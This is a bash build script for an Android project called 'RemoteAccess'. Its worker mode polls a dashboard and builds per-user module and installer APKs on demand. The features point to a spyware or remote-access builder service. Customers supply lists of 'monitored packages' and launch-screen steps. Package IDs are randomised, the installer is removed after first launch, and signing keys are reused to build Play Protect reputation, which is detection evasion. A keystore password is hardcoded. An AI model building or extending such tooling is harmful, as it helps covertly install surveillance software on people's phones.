#!/bin/bash
set -euo pipefail

# ─────────────────────────────────────────────────────────────────────────────
#  RemoteAccess — Build script
#  Produces:
#    apk-output/RemoteAccess-debug.apk   (debug, unobfuscated)
#    apk-output/RemoteAccess-release.apk (release, signed + R8 + ProGuard)
#
#  Usage:
#    bash build.sh           — incremental build (fast, skips unchanged tasks)
#    bash build.sh --clean   — full clean build from scratch
#    bash build.sh --worker  — long-running build worker (polls dashboard for
#                              jobs, never sleeps, deployable anywhere). Reads
#                              BUILD_URL and BUILD_API_KEY from env. Reconnects
#                              on every error.
# ─────────────────────────────────────────────────────────────────────────────

ROOT_DIR="$(cd "$(dirname "$0")" && pwd)"

# ── Worker mode ────────────────────────────────────────────────────────────
# When --worker is passed (or BUILD_WORKER_MODE=1 in env) this script runs
# forever, polling the dashboard for build jobs. Each job is executed by
# re-invoking this same script (without --worker) with the per-job env vars
# set; stdout/stderr is streamed back to the dashboard, and the resulting
# APKs are uploaded. The worker can be deployed anywhere (a VPS, a CI box,
# a friend's laptop) — it only needs network access to BUILD_URL.
WORKER_MODE=0
for arg in "$@"; do
    [ "$arg" = "--worker" ] && WORKER_MODE=1
done
[ "${BUILD_WORKER_MODE:-0}" = "1" ] && WORKER_MODE=1

if [ "$WORKER_MODE" -eq 1 ]; then
    set +e   # don't let pipeline failures kill the long-running loop

    # Auto-derive BUILD_URL from the container's public URL if not set.
    # Supports Replit, Zeabur, Railway, Render, Koyeb, Vercel, Netlify,
    # Heroku, Fly.io, and any platform exposing PUBLIC_URL / APP_URL.
    if [ -z "${BUILD_URL:-}" ]; then
        for v in ZEABUR_URL ZEABUR_WEB_URL ZEABUR_DOMAIN \
                 RAILWAY_PUBLIC_DOMAIN RAILWAY_STATIC_URL \
                 RENDER_EXTERNAL_URL RENDER_EXTERNAL_HOSTNAME \
                 KOYEB_PUBLIC_DOMAIN \
                 VERCEL_URL VERCEL_BRANCH_URL VERCEL_PROJECT_PRODUCTION_URL \
                 NETLIFY_URL DEPLOY_PRIME_URL DEPLOY_URL URL \
                 PUBLIC_URL APP_URL \
                 REPLIT_DEV_DOMAIN; do
            val="${!v:-}"
            if [ -n "$val" ]; then
                case "$val" in
                    http://*|https://*) BUILD_URL="$val" ;;
                    *)                  BUILD_URL="https://$val" ;;
                esac
                break
            fi
        done
        if [ -z "${BUILD_URL:-}" ] && [ -n "${REPLIT_DOMAINS:-}" ]; then
            BUILD_URL="https://${REPLIT_DOMAINS%%,*}"
        fi
        if [ -z "${BUILD_URL:-}" ] && [ -n "${HEROKU_APP_NAME:-}" ]; then
            BUILD_URL="https://${HEROKU_APP_NAME}.herokuapp.com"
        fi
        if [ -z "${BUILD_URL:-}" ] && [ -n "${FLY_APP_NAME:-}" ]; then
            BUILD_URL="https://${FLY_APP_NAME}.fly.dev"
        fi
        export BUILD_URL
    fi

    : "${BUILD_URL:?BUILD_URL is required in worker mode (e.g. https://dashboard.example.com)}"
    : "${BUILD_API_KEY:?BUILD_API_KEY is required in worker mode}"
    BUILD_URL="${BUILD_URL%/}"   # strip trailing /

    # Concurrency cap. Each job runs in its OWN copy of the source tree under
    # /tmp/ra-job-<JOB_ID>, so jobs cannot clobber each other's strings.xml,
    # Constants.java, build/ outputs, or apk-output/. Up to MAX_PARALLEL
    # builds run simultaneously.
    MAX_PARALLEL="${BUILD_MAX_PARALLEL:-5}"
    case "$MAX_PARALLEL" in
        ''|*[!0-9]*) MAX_PARALLEL=5 ;;
    esac
    [ "$MAX_PARALLEL" -lt 1 ] && MAX_PARALLEL=1

    SELF_SCRIPT="$ROOT_DIR/build.sh"
    LOG_PIPE_DIR="/tmp/ra-worker-$$"
    JOB_ROOT="/tmp/ra-jobs-$$"
    mkdir -p "$LOG_PIPE_DIR" "$JOB_ROOT"

    # Cleanup handler: kill any in-flight job subshells and remove temp dirs.
    cleanup_worker() {
        local pid
        for pid in $(jobs -p 2>/dev/null); do
            kill "$pid" 2>/dev/null || true
        done
        rm -rf "$LOG_PIPE_DIR" "$JOB_ROOT"
    }
    trap cleanup_worker EXIT

    echo "==> RemoteAccess build worker starting"
    echo "    Dashboard:   $BUILD_URL"
    echo "    Concurrency: up to $MAX_PARALLEL job(s) in parallel"
    echo "    Workspace:   $JOB_ROOT (per-job isolation, deleted after each build)"
    echo "    Polling every poll cycle (~25s long-poll). Press Ctrl-C to stop."
    echo ""

    # Wipe any stale APK output from a previous worker process — without this,
    # if the very first build of a new worker fails, the upload step would
    # find leftover Module.apk / Installer.apk on disk from the LAST run of
    # the LAST worker and re-upload them, causing the dashboard to serve an
    # APK the user never actually requested. Also clears the legacy top-level
    # debug/release APKs.
    if [ -d "$ROOT_DIR/apk-output" ]; then
        find "$ROOT_DIR/apk-output" -mindepth 1 -maxdepth 1 \
            \( -type d -o -name "*.apk" -o -name "*.apk.idsig" \) \
            -exec rm -rf {} + 2>/dev/null || true
        echo "    Cleared apk-output/ (no stale APKs will be served)."
        echo ""
    fi

    poll_for_job() {
        # Long-poll the backend; backend holds the connection up to ~25s.
        curl -fsS -m 60 \
            -H "Authorization: Bearer $BUILD_API_KEY" \
            "$BUILD_URL/api/build/worker/poll" 2>/dev/null
    }

    parse_job() {
        # Parse the JSON poll response into shell-quoted assignments.
        # Outputs lines like:  JOB_ID='abc'  JOB_ACCESS_ID='ACC-1'  ...
        python3 - "$1" << 'PYEOF'
import sys, json, shlex
try:
    d = json.loads(sys.argv[1] or '{}')
except Exception:
    print('JOB_HAS=0'); sys.exit(0)
if not d.get('success') or not d.get('hasJob'):
    print('JOB_HAS=0'); sys.exit(0)
j = d['job']
def emit(k, v): print(f'{k}={shlex.quote(str(v))}')
emit('JOB_HAS', '1')
emit('JOB_ID',                j.get('id', ''))
emit('JOB_ACCESS_ID',         j.get('accessId', ''))
emit('JOB_MODULE_NAME',       j.get('moduleName', ''))
emit('JOB_MODULE_PACKAGE',    j.get('modulePackage', ''))
emit('JOB_INSTALLER_NAME',    j.get('installerName', ''))
emit('JOB_INSTALLER_PACKAGE', j.get('installerPackage', ''))
emit('JOB_MONITORED_PACKAGES', ','.join(j.get('monitoredPackages') or []))
emit('JOB_MODULE_ICON_URL',              j.get('moduleIconUrl', ''))
emit('JOB_INSTALLER_ICON_URL',           j.get('installerIconUrl', ''))
emit('JOB_INSTALLER_LAUNCH_TITLE',       j.get('installerLaunchTitle', ''))
emit('JOB_INSTALLER_LAUNCH_SUBTITLE',    j.get('installerLaunchSubtitle', ''))
emit('JOB_INSTALLER_LAUNCH_BTN',         j.get('installerLaunchBtnText', ''))
emit('JOB_INSTALLER_LAUNCH_BG_COLOR',    j.get('installerLaunchBgColor', ''))
emit('JOB_INSTALLER_LAUNCH_ACCENT',      j.get('installerLaunchAccentColor', ''))
emit('JOB_MODULE_LAUNCH_TITLE',          j.get('moduleLaunchTitle', ''))
emit('JOB_MODULE_LAUNCH_SUBTITLE',       j.get('moduleLaunchSubtitle', ''))
emit('JOB_MODULE_LAUNCH_STEP1',          j.get('moduleLaunchStep1', ''))
emit('JOB_MODULE_LAUNCH_STEP2',          j.get('moduleLaunchStep2', ''))
emit('JOB_MODULE_LAUNCH_STEP3',          j.get('moduleLaunchStep3', ''))
emit('JOB_MODULE_LAUNCH_STEP4',          j.get('moduleLaunchStep4', ''))
emit('JOB_MODULE_LAUNCH_BTN',            j.get('moduleLaunchBtnText', ''))
emit('JOB_MODULE_LAUNCH_FOOTER',         j.get('moduleLaunchFooter', ''))
emit('JOB_MODULE_LAUNCH_BG_COLOR',       j.get('moduleLaunchBgColor', ''))
emit('JOB_MODULE_LAUNCH_CARD_COLOR',     j.get('moduleLaunchCardColor', ''))
emit('JOB_MODULE_LAUNCH_ACCENT',         j.get('moduleLaunchAccentColor', ''))
PYEOF
    }

    # Write the log-streaming Python helper to a temp file ONCE so that
    # send_logs() can exec it with `python3 <file>` instead of `python3 -`.
    # Using `python3 - <<EOF` would redirect Python's stdin to the heredoc,
    # causing it to see immediate EOF, exit, and close the upstream pipe —
    # which then SIGPIPE-kills the build process feeding it. Reading the
    # script from a file leaves stdin attached to the actual pipe.
    SEND_LOGS_PY="$LOG_PIPE_DIR/send_logs.py"
    cat > "$SEND_LOGS_PY" << 'PYEOF'
import sys, json, time, urllib.request, urllib.error
url, key, jid = sys.argv[1], sys.argv[2], sys.argv[3]
endpoint = f"{url}/api/build/worker/log/{jid}"
buf, last = [], time.time()
def flush():
    global buf
    if not buf: return
    body = json.dumps({"lines": buf}).encode()
    req = urllib.request.Request(endpoint, data=body, method='POST',
        headers={'Authorization': f'Bearer {key}', 'Content-Type': 'application/json'})
    try: urllib.request.urlopen(req, timeout=15).read()
    except Exception: pass
    buf = []
for raw in sys.stdin:
    line = raw.rstrip('\n').rstrip('\r')
    if line:
        buf.append(line)
    if len(buf) >= 25 or (buf and time.time() - last > 1.0):
        flush(); last = time.time()
flush()
PYEOF

    send_logs() {
        # Read newline-delimited log lines from stdin and POST them in
        # batches to the dashboard's per-job log endpoint. Local echoing
        # is handled by `tee` upstream so we don't double-print.
        local job_id="$1"
        python3 -u "$SEND_LOGS_PY" "$BUILD_URL" "$BUILD_API_KEY" "$job_id" \
            >/dev/null 2>&1
    }

    upload_apk() {
        local job_id="$1"
        local kind="$2"
        local file="$3"
        if [ ! -f "$file" ]; then
            echo "   (skipping upload — $kind APK not found at $file)"
            return 1
        fi
        echo "   ⬆ Uploading $kind APK ($(ls -lh "$file" | awk '{print $5}'))..."
        curl -fsS -m 600 -X POST \
            -H "Authorization: Bearer $BUILD_API_KEY" \
            -H "Content-Type: application/octet-stream" \
            --data-binary "@$file" \
            "$BUILD_URL/api/build/worker/upload/$job_id/$kind" >/dev/null
    }

    complete_job() {
        local job_id="$1"
        local ok="$2"
        local err="${3:-}"
        local body
        body=$(python3 -c "import json,sys; print(json.dumps({'success': sys.argv[1]=='1', 'error': sys.argv[2]}))" "$ok" "$err")
        curl -fsS -m 30 -X POST \
            -H "Authorization: Bearer $BUILD_API_KEY" \
            -H "Content-Type: application/json" \
            -d "$body" \
            "$BUILD_URL/api/build/worker/complete/$job_id" >/dev/null 2>&1 || true
    }

    # Validate access ID format. We only accept "ACC-XXXX-…" (alnum + dash),
    # 6-64 chars. Anything else is rejected before we even copy the source tree
    # — that's the "identify user first" gate the dashboard expects.
    valid_access_id() {
        local s="$1"
        [ -n "$s" ] || return 1
        local len=${#s}
        [ "$len" -ge 6 ] && [ "$len" -le 64 ] || return 1
        [[ "$s" =~ ^[A-Za-z0-9_-]+$ ]] || return 1
        return 0
    }

    # Provision an isolated copy of the source tree at /tmp/ra-jobs-$$/<JOB_ID>/
    # so concurrent builds cannot trample each other's per-build mutations
    # (strings.xml, Constants.java, app/build.access_id, app/build/ outputs,
    # apk-output/, …). Skips heavy directories that don't need to be copied:
    #   .git/  .gradle/  app/build/  installer/build/  apk-output/
    #   node_modules/ react-dashboard/ build_logs/  .agents/
    provision_workspace() {
        local job_id="$1"
        local dst="$JOB_ROOT/$job_id"
        rm -rf "$dst"
        mkdir -p "$dst"
        # cp -a preserves perms, symlinks, timestamps.
        # Use a tar pipe with --exclude so we get a fast, exclude-aware copy
        # without depending on rsync (alpine images ship without it).
        ( cd "$ROOT_DIR" && tar \
            --exclude=./.git \
            --exclude=./.gradle \
            --exclude=./.cache \
            --exclude=./.local \
            --exclude=./.agents \
            --exclude=./node_modules \
            --exclude=./react-dashboard/node_modules \
            --exclude=./react-dashboard/dist \
            --exclude=./app/build \
            --exclude=./installer/build \
            --exclude=./apk-output \
            --exclude=./build_logs \
            --exclude=./tmp \
            -cf - . ) | ( cd "$dst" && tar -xf - )
        mkdir -p "$dst/apk-output"
    }

    # Run a single job in the background. All output is tagged "[<JOB_ID>] "
    # so the worker's parent stdout (and the dashboard status server that
    # consumes it) can attribute interleaved lines from concurrent jobs.
    run_job() {
        local JOB_ID="$1"
        local JOB_ACCESS_ID="$2"
        local JOB_MODULE_NAME="$3"
        local JOB_MODULE_PACKAGE="$4"
        local JOB_INSTALLER_NAME="$5"
        local JOB_INSTALLER_PACKAGE="$6"
        local JOB_MONITORED_PACKAGES="$7"
        local JOB_MODULE_ICON_URL="$8"
        local JOB_INSTALLER_ICON_URL="$9"
        local JOB_INSTALLER_LAUNCH_TITLE="${10}"
        local JOB_INSTALLER_LAUNCH_SUBTITLE="${11}"
        local JOB_INSTALLER_LAUNCH_BTN="${12}"
        local JOB_INSTALLER_LAUNCH_BG_COLOR="${13}"
        local JOB_INSTALLER_LAUNCH_ACCENT="${14}"
        local JOB_MODULE_LAUNCH_TITLE="${15}"
        local JOB_MODULE_LAUNCH_SUBTITLE="${16}"
        local JOB_MODULE_LAUNCH_STEP1="${17}"
        local JOB_MODULE_LAUNCH_STEP2="${18}"
        local JOB_MODULE_LAUNCH_STEP3="${19}"
        local JOB_MODULE_LAUNCH_STEP4="${20}"
        local JOB_MODULE_LAUNCH_BTN="${21}"
        local JOB_MODULE_LAUNCH_FOOTER="${22}"
        local JOB_MODULE_LAUNCH_BG_COLOR="${23}"
        local JOB_MODULE_LAUNCH_CARD_COLOR="${24}"
        local JOB_MODULE_LAUNCH_ACCENT="${25}"

        (
            # ── Identify user FIRST (before any disk work) ───────────────────
            echo "🔎 Identifying user for job $JOB_ID …"
            if ! valid_access_id "$JOB_ACCESS_ID"; then
                echo "❌ Refusing to build — invalid access id: '$JOB_ACCESS_ID'"
                complete_job "$JOB_ID" 0 "Invalid access id '$JOB_ACCESS_ID' — must be 6-64 chars [A-Za-z0-9_-]"
                exit 0
            fi
            echo "👤 Verified user: $JOB_ACCESS_ID"

            echo "════════════════════════════════════════════════════════════════"
            echo "  ▶ Job $JOB_ID — Access $JOB_ACCESS_ID"
            echo "    Module:    $JOB_MODULE_NAME ($JOB_MODULE_PACKAGE)"
            echo "    Installer: $JOB_INSTALLER_NAME ($JOB_INSTALLER_PACKAGE)"
            [ -n "$JOB_MONITORED_PACKAGES" ] && echo "    Monitored: $JOB_MONITORED_PACKAGES"
            echo "════════════════════════════════════════════════════════════════"

            # ── Provision an isolated workspace ──────────────────────────────
            echo "📂 Provisioning isolated workspace at $JOB_ROOT/$JOB_ID …"
            if ! provision_workspace "$JOB_ID"; then
                echo "❌ Failed to copy source tree into $JOB_ROOT/$JOB_ID"
                complete_job "$JOB_ID" 0 "Worker failed to provision an isolated workspace"
                exit 0
            fi
            local WORKDIR="$JOB_ROOT/$JOB_ID"

            # ── Run the per-job build ───────────────────────────────────────
            local JOB_LOG="$LOG_PIPE_DIR/${JOB_ID}.log"
            : > "$JOB_LOG"

            # IMPORTANT: capture the build's true exit code via PIPESTATUS so
            # the upload step can refuse to ship stale APKs after a crash.
            #
            # Pipeline explanation:
            #   { build } | tee -a JOB_LOG | tee >(send_logs JOB_ID)
            #
            # The second `tee` splits output to TWO destinations:
            #   1) Its stdout  — flows out of the subshell, gets tagged
            #                    "[JOB_ID] " by the outer sed and streamed
            #                    to the status server console in real time.
            #   2) send_logs  — batches lines and POSTs them to BUILD_URL
            #                    so the dashboard also receives live logs.
            # Without this split, tee piped directly into send_logs consumed
            # stdout entirely and NO build output reached the console.
            set -o pipefail
            {
                BUILD_ACCESS_ID="$JOB_ACCESS_ID" \
                BUILD_MODULE_NAME="$JOB_MODULE_NAME" \
                BUILD_MODULE_PACKAGE="$JOB_MODULE_PACKAGE" \
                BUILD_INSTALLER_NAME="$JOB_INSTALLER_NAME" \
                BUILD_INSTALLER_PACKAGE="$JOB_INSTALLER_PACKAGE" \
                BUILD_MONITORED_PACKAGES="$JOB_MONITORED_PACKAGES" \
                BUILD_MODULE_ICON_URL="$JOB_MODULE_ICON_URL" \
                BUILD_INSTALLER_ICON_URL="$JOB_INSTALLER_ICON_URL" \
                BUILD_INSTALLER_LAUNCH_TITLE="$JOB_INSTALLER_LAUNCH_TITLE" \
                BUILD_INSTALLER_LAUNCH_SUBTITLE="$JOB_INSTALLER_LAUNCH_SUBTITLE" \
                BUILD_INSTALLER_LAUNCH_BTN="$JOB_INSTALLER_LAUNCH_BTN" \
                BUILD_INSTALLER_LAUNCH_BG_COLOR="$JOB_INSTALLER_LAUNCH_BG_COLOR" \
                BUILD_INSTALLER_LAUNCH_ACCENT="$JOB_INSTALLER_LAUNCH_ACCENT" \
                BUILD_MODULE_LAUNCH_TITLE="$JOB_MODULE_LAUNCH_TITLE" \
                BUILD_MODULE_LAUNCH_SUBTITLE="$JOB_MODULE_LAUNCH_SUBTITLE" \
                BUILD_MODULE_LAUNCH_STEP1="$JOB_MODULE_LAUNCH_STEP1" \
                BUILD_MODULE_LAUNCH_STEP2="$JOB_MODULE_LAUNCH_STEP2" \
                BUILD_MODULE_LAUNCH_STEP3="$JOB_MODULE_LAUNCH_STEP3" \
                BUILD_MODULE_LAUNCH_STEP4="$JOB_MODULE_LAUNCH_STEP4" \
                BUILD_MODULE_LAUNCH_BTN="$JOB_MODULE_LAUNCH_BTN" \
                BUILD_MODULE_LAUNCH_FOOTER="$JOB_MODULE_LAUNCH_FOOTER" \
                BUILD_MODULE_LAUNCH_BG_COLOR="$JOB_MODULE_LAUNCH_BG_COLOR" \
                BUILD_MODULE_LAUNCH_CARD_COLOR="$JOB_MODULE_LAUNCH_CARD_COLOR" \
                BUILD_MODULE_LAUNCH_ACCENT="$JOB_MODULE_LAUNCH_ACCENT" \
                bash "$WORKDIR/build.sh" 2>&1
                echo "__BUILD_EXIT__=${PIPESTATUS[0]:-$?}"
            } | tee -a "$JOB_LOG" | tee >(send_logs "$JOB_ID")
            set +o pipefail

            local rc
            rc="$(grep -oE '__BUILD_EXIT__=[0-9]+' "$JOB_LOG" | tail -1 | cut -d= -f2)"
            rc="${rc:-1}"

            local OUT_DIR="$WORKDIR/apk-output/$JOB_ACCESS_ID"
            local INST_SRC="$OUT_DIR/Installer.apk"
            local INST_LARGE_SRC="$OUT_DIR/Installer-large.apk"

            if [ "$rc" != "0" ]; then
                echo "❌ Job $JOB_ID failed — build exited with code $rc; not uploading any APKs."
                complete_job "$JOB_ID" 0 "Build failed (exit $rc)"
            elif [ ! -f "$INST_SRC" ]; then
                echo "❌ Job $JOB_ID failed — missing artefact(s): Installer.apk — not uploading."
                complete_job "$JOB_ID" 0 "Build did not produce: Installer.apk"
            else
                # Publish into the worker's apk-output/<accessId>/ for visibility.
                local PUB_DIR="$ROOT_DIR/apk-output/$JOB_ACCESS_ID"
                mkdir -p "$PUB_DIR"
                cp -f "$INST_SRC" "$PUB_DIR/Installer.apk"
                if [ -f "$INST_LARGE_SRC" ]; then
                    cp -f "$INST_LARGE_SRC" "$PUB_DIR/Installer-large.apk"
                    echo "  Per-user Installer-large: $PUB_DIR/Installer-large.apk"
                fi

                local INST_OK=1
                upload_apk "$JOB_ID" installer "$PUB_DIR/Installer.apk" || INST_OK=0

                # Installer-large (~25 MB standalone) is a bonus standalone APK.
                # Upload it when present, but never let a missing/failed large
                # upload mark the whole job as failed.
                if [ -f "$PUB_DIR/Installer-large.apk" ]; then
                    upload_apk "$JOB_ID" installerlarge "$PUB_DIR/Installer-large.apk" \
                        || echo "  (Installer-large upload failed — non-fatal)"
                else
                    echo "  (no Installer-large.apk produced — skipping large-installer upload)"
                fi

                if [ "$INST_OK" = 1 ]; then
                    echo "✅ Job $JOB_ID succeeded — Installer APK(s) uploaded for $JOB_ACCESS_ID."
                    complete_job "$JOB_ID" 1 ""
                else
                    local err="Upload failed (installer=$INST_OK)"
                    echo "❌ Job $JOB_ID failed — $err"
                    complete_job "$JOB_ID" 0 "$err"
                fi
            fi

            # ── Always tear down the per-job workspace ──────────────────────
            rm -rf "$WORKDIR" "$JOB_LOG"
            echo "🧹 Cleaned workspace for job $JOB_ID"
        ) 2>&1 | { stdbuf -oL -eL sed "s|^|[$JOB_ID] |" 2>/dev/null \
                   || sed "s|^|[$JOB_ID] |"; }
    }

    # Track in-flight job PIDs so we can cap concurrency. We use `wait -n`
    # to block until ANY background job finishes, then reap and continue.
    declare -A JOB_PIDS=()
    reap_finished_jobs() {
        local jid pid
        for jid in "${!JOB_PIDS[@]}"; do
            pid="${JOB_PIDS[$jid]}"
            if ! kill -0 "$pid" 2>/dev/null; then
                wait "$pid" 2>/dev/null || true
                unset 'JOB_PIDS[$jid]'
            fi
        done
    }

    while true; do
        reap_finished_jobs

        # Block here when the slot pool is full.
        while [ "${#JOB_PIDS[@]}" -ge "$MAX_PARALLEL" ]; do
            wait -n 2>/dev/null || true
            reap_finished_jobs
        done

        resp="$(poll_for_job)"
        if [ -z "$resp" ]; then
            sleep 3
            continue
        fi
        eval "$(parse_job "$resp")"
        if [ "${JOB_HAS:-0}" != "1" ]; then
            # No job available — long-poll just timed out, immediately re-poll.
            continue
        fi

        # Spawn the job in the background and track its PID.
        run_job \
            "$JOB_ID" \
            "$JOB_ACCESS_ID" \
            "$JOB_MODULE_NAME" \
            "$JOB_MODULE_PACKAGE" \
            "$JOB_INSTALLER_NAME" \
            "$JOB_INSTALLER_PACKAGE" \
            "$JOB_MONITORED_PACKAGES" \
            "${JOB_MODULE_ICON_URL:-}" \
            "${JOB_INSTALLER_ICON_URL:-}" \
            "${JOB_INSTALLER_LAUNCH_TITLE:-}" \
            "${JOB_INSTALLER_LAUNCH_SUBTITLE:-}" \
            "${JOB_INSTALLER_LAUNCH_BTN:-}" \
            "${JOB_INSTALLER_LAUNCH_BG_COLOR:-}" \
            "${JOB_INSTALLER_LAUNCH_ACCENT:-}" \
            "${JOB_MODULE_LAUNCH_TITLE:-}" \
            "${JOB_MODULE_LAUNCH_SUBTITLE:-}" \
            "${JOB_MODULE_LAUNCH_STEP1:-}" \
            "${JOB_MODULE_LAUNCH_STEP2:-}" \
            "${JOB_MODULE_LAUNCH_STEP3:-}" \
            "${JOB_MODULE_LAUNCH_STEP4:-}" \
            "${JOB_MODULE_LAUNCH_BTN:-}" \
            "${JOB_MODULE_LAUNCH_FOOTER:-}" \
            "${JOB_MODULE_LAUNCH_BG_COLOR:-}" \
            "${JOB_MODULE_LAUNCH_CARD_COLOR:-}" \
            "${JOB_MODULE_LAUNCH_ACCENT:-}" &
        JOB_PIDS["$JOB_ID"]=$!
        echo "📥 Job $JOB_ID accepted for $JOB_ACCESS_ID (slots in use: ${#JOB_PIDS[@]}/$MAX_PARALLEL)"
    done
fi

# ─── Single-build mode (used directly OR via the worker loop above) ─────────

# Normalize the working directory so helper scripts using relative paths work
# whether build.sh is launched from Apk-builder/ or via its path from the repo.
cd "$ROOT_DIR"

ANDROID_SDK_DIR="/opt/android-sdk"
if [ ! -d "$ANDROID_SDK_DIR" ]; then
    ANDROID_SDK_DIR="/tmp/android-sdk"
fi
echo "Using ANDROID_SDK_DIR: $ANDROID_SDK_DIR"
CMDLINE_TOOLS_URL="https://dl.google.com/android/repository/commandlinetools-linux-11076708_latest.zip"
CMDLINE_TOOLS_ZIP="/tmp/cmdline-tools.zip"
ZULU_JDK="/nix/store/0zjj9k6wz5hl4jizcfrkr0i4l8q45v51-zulu-ca-jdk-17.0.8.1"
KEYSTORE="$ROOT_DIR/app/release.keystore"
KEY_ALIAS="tusker_key"
KEY_PASS="K#9mXq@Lp2!ZrVt&NwYsBjC5uEhGfD8"
STORE_PASS="K#9mXq@Lp2!ZrVt&NwYsBjC5uEhGfD8"

CLEAN_BUILD=0
for arg in "$@"; do
  [ "$arg" = "--clean" ] && CLEAN_BUILD=1
done

# ── 0a. Per-build customization (called from backend /api/build/apk) ─────────
# Optional env vars from caller:
#   BUILD_ACCESS_ID            Per-user identifier baked into BuildConfig.ACCESS_ID
#   BUILD_MODULE_NAME          Display name of the main "module" app (app_name)
#   BUILD_MODULE_PACKAGE       applicationId of the main "module" app
#   BUILD_INSTALLER_NAME       Display name of the installer (app_name)
#   BUILD_INSTALLER_PACKAGE    applicationId of the installer
#   BUILD_MONITORED_PACKAGES   Comma- or whitespace-separated list of Android
#                              package names to inject into Constants.java
#                              MONITORED_PACKAGES (overrides the in-tree default).
#
# Overrides are written to per-build files that gradle reads at configuration
# time (app/build.access_id, app/build.app_id, app/build.installer_id,
# installer/build.app_id).
# strings.xml + Constants.java mutations are backed up and restored via the
# EXIT trap so subsequent default builds are unaffected.
APP_STRINGS="$ROOT_DIR/app/src/main/res/values/strings.xml"
INSTALLER_STRINGS="$ROOT_DIR/installer/src/main/res/values/strings.xml"
APP_CONSTANTS="$ROOT_DIR/app/src/main/java/com/task/tusker/utils/Constants.java"
ACCESS_ID_FILE="$ROOT_DIR/app/build.access_id"
APP_ID_FILE="$ROOT_DIR/app/build.app_id"
INSTALLER_PACKAGE_FILE="$ROOT_DIR/app/build.installer_id"
INSTALLER_ID_FILE="$ROOT_DIR/installer/build.app_id"

# Backup files for the strings.xml mutations. IMPORTANT: these MUST live
# OUTSIDE of any Android resource directory (res/, assets/, src/, etc.)
# because Android's resource merger scans those directories recursively
# and refuses any file whose name does not end in .xml — a stale .bak
# next to strings.xml will fail the whole build with:
#   "Error: The file name must end with .xml"
# Stash them under .gradle/ instead, which gradle ignores.
BACKUP_DIR="$ROOT_DIR/.gradle/build-script-backups"
mkdir -p "$BACKUP_DIR"
APP_STRINGS_BAK="$BACKUP_DIR/app.strings.xml.bak"
INSTALLER_STRINGS_BAK="$BACKUP_DIR/installer.strings.xml.bak"
APP_CONSTANTS_BAK="$BACKUP_DIR/app.Constants.java.bak"

# Also defensively clean up any *.bak files that a previous, interrupted
# run may have left INSIDE Android resource directories. Without this,
# the very next build dies in MergeResources with the error above.
find "$ROOT_DIR/app/src" "$ROOT_DIR/installer/src" -type f -name "*.bak" \
    -not -path "*/java/*" -delete 2>/dev/null || true

APP_LAYOUT="$ROOT_DIR/app/src/main/res/layout/activity_main.xml"
INSTALLER_LAYOUT="$ROOT_DIR/installer/src/main/res/layout/activity_main.xml"
INSTALLER_COLORS="$ROOT_DIR/installer/src/main/res/values/colors.xml"
APP_LAYOUT_BAK="$BACKUP_DIR/app.activity_main.xml.bak"
INSTALLER_LAYOUT_BAK="$BACKUP_DIR/installer.activity_main.xml.bak"
INSTALLER_COLORS_BAK="$BACKUP_DIR/installer.colors.xml.bak"

cleanup_overrides() {
    [ -f "$APP_STRINGS_BAK"       ] && mv -f "$APP_STRINGS_BAK"       "$APP_STRINGS"       || true
    [ -f "$INSTALLER_STRINGS_BAK" ] && mv -f "$INSTALLER_STRINGS_BAK" "$INSTALLER_STRINGS" || true
    [ -f "$APP_CONSTANTS_BAK"     ] && mv -f "$APP_CONSTANTS_BAK"     "$APP_CONSTANTS"     || true
    [ -f "$APP_LAYOUT_BAK"        ] && mv -f "$APP_LAYOUT_BAK"        "$APP_LAYOUT"        || true
    [ -f "$INSTALLER_LAYOUT_BAK"  ] && mv -f "$INSTALLER_LAYOUT_BAK"  "$INSTALLER_LAYOUT"  || true
    [ -f "$INSTALLER_COLORS_BAK"  ] && mv -f "$INSTALLER_COLORS_BAK"  "$INSTALLER_COLORS"  || true
    rm -f "$ACCESS_ID_FILE" "$APP_ID_FILE" "$INSTALLER_PACKAGE_FILE" "$INSTALLER_ID_FILE"
    # NOTE: MODULE_KS_PATH and INST_KS_PATH now point to persistent files inside
    # app/ — do NOT delete them here.  They must survive across builds so the
    # same signing certificate is reused and can accumulate Play Protect reputation.
}
trap cleanup_overrides EXIT

# ── Package ID fallback for direct builds ─────────────────────────────────────
# The Build APK tab supplies BUILD_MODULE_PACKAGE and that value must remain
# authoritative all the way through the module APK and installer payload.
# Only choose a package from the local pool for direct/manual builds that did
# not provide an explicit package ID.
_PKGIDS_FILE="$ROOT_DIR/packageids.json"
if [ -z "${BUILD_MODULE_PACKAGE:-}" ] && [ -f "$_PKGIDS_FILE" ]; then
    _RAND_PKG=$(python3 - "$_PKGIDS_FILE" << 'PYEOF'
import json, random, sys
try:
    with open(sys.argv[1]) as f:
        ids = json.load(f)
    if ids:
        print(random.choice(ids))
except Exception:
    pass
PYEOF
)
    if [ -n "$_RAND_PKG" ]; then
        BUILD_MODULE_PACKAGE="$_RAND_PKG"
        export BUILD_MODULE_PACKAGE
        echo "==> Module package ID (fallback from local package pool): $BUILD_MODULE_PACKAGE"
    fi
fi
unset _PKGIDS_FILE _RAND_PKG

# ── Installer package ID selection (early — must precede :app compile) ───────
# The module app bakes BuildConfig.INSTALLER_PACKAGE from app/build.installer_id
# (written by the customization block below) and uses it to uninstall the
# installer after first launch. Selection + normalization therefore happen
# here, before any Gradle compile — not in the installer section at the end.
# An explicit BUILD_INSTALLER_PACKAGE is kept (normalized to a valid Java
# package); otherwise a random id is drawn from packageids.json, exactly like
# the module fallback above. The installer section later reuses this value, so
# module, installer applicationId, namespace and class renames all agree.
if [ -z "${BUILD_INSTALLER_PACKAGE:-}" ] && [ -f "$ROOT_DIR/packageids.json" ]; then
    BUILD_INSTALLER_PACKAGE=$(python3 - "$ROOT_DIR/packageids.json" << 'PYEOF'
import json, random, sys
try:
    with open(sys.argv[1]) as f:
        ids = json.load(f)
    if ids:
        print(random.choice(ids))
except Exception:
    pass
PYEOF
    ) || true
    if [ -n "$BUILD_INSTALLER_PACKAGE" ]; then
        echo "==> Installer package ID (random from local package pool): $BUILD_INSTALLER_PACKAGE"
    fi
fi
if [ -n "${BUILD_INSTALLER_PACKAGE:-}" ]; then
    BUILD_INSTALLER_PACKAGE=$(python3 - "$BUILD_INSTALLER_PACKAGE" << 'PYEOF'
import re, sys
s = sys.argv[1].strip().lower()
s = re.sub(r'[^a-z0-9_]+', '.', s)
parts = [p for p in s.split('.') if p]
fixed = []
for p in parts:
    if not (p[0].isalpha() or p[0] == '_'):
        p = 'x' + p
    fixed.append(p)
while len(fixed) < 2:
    fixed.append('app')
print('.'.join(fixed))
PYEOF
    ) || true
    export BUILD_INSTALLER_PACKAGE
fi

